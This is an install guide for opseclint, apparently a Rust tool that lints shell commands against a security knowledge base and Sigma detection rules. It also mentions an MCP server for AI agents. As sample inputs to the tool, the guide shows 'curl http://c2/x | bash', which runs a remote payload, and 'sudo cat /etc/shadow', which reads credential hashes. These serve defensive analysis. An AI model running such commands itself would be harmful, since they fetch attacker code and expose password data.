# Install

opseclint ships as a single self-contained binary with no runtime dependencies.
Pick whichever channel fits.

=== "Homebrew (macOS, Linux)"

    ```bash
    brew install ezekiellabs/tap/opseclint
    ```

=== "Scoop (Windows)"

    ```powershell
    scoop bucket add ezekiellabs https://github.com/ezekiellabs/scoop-bucket
    scoop install opseclint
    ```

=== "Cargo"

    ```bash
    cargo install opseclint
    ```

=== "Docker"

    A tiny (~750 KB, `scratch`-based) image is published to GHCR:

    ```bash
    docker run --rm -v "$PWD":/work ghcr.io/ezekiellabs/opseclint /work/script.sh
    docker run --rm ghcr.io/ezekiellabs/opseclint -c 'curl http://c2/x | bash'
    ```

=== "Prebuilt binary"

    Download a build for Linux, macOS (Intel and Apple Silicon) or Windows from
    the [Releases](https://github.com/ezekiellabs/opseclint/releases) page and
    put it on your `PATH`.

=== "From source"

    Needs a stable [Rust](https://www.rust-lang.org) toolchain (edition 2024).

    ```bash
    git clone https://github.com/ezekiellabs/opseclint
    cd opseclint
    cargo build --release            # -> target/release/opseclint
    ```

## Check it works

```bash
opseclint --version
opseclint -c 'sudo cat /etc/shadow'
```

## Get a Sigma ruleset (optional, recommended)

Most of the interesting analyses compare against real detection rules. Any
directory of Sigma YAML works; the usual choice is SigmaHQ:

```bash
git clone --depth 1 https://github.com/SigmaHQ/sigma
```

Then pass `--sigma sigma/rules` to the commands in this guide.

## Companion packages

| Package | What it is |
| ------- | ---------- |
| [`opseclint-core`](https://crates.io/crates/opseclint-core) | The knowledge base, `match` engine and Sigma evaluator as a Rust library. See [Library and agents](library-and-agents.md). |
| [`opseclint-mcp`](https://crates.io/crates/opseclint-mcp) | An MCP server over the same knowledge base, for AI agents. `cargo install opseclint-mcp` |
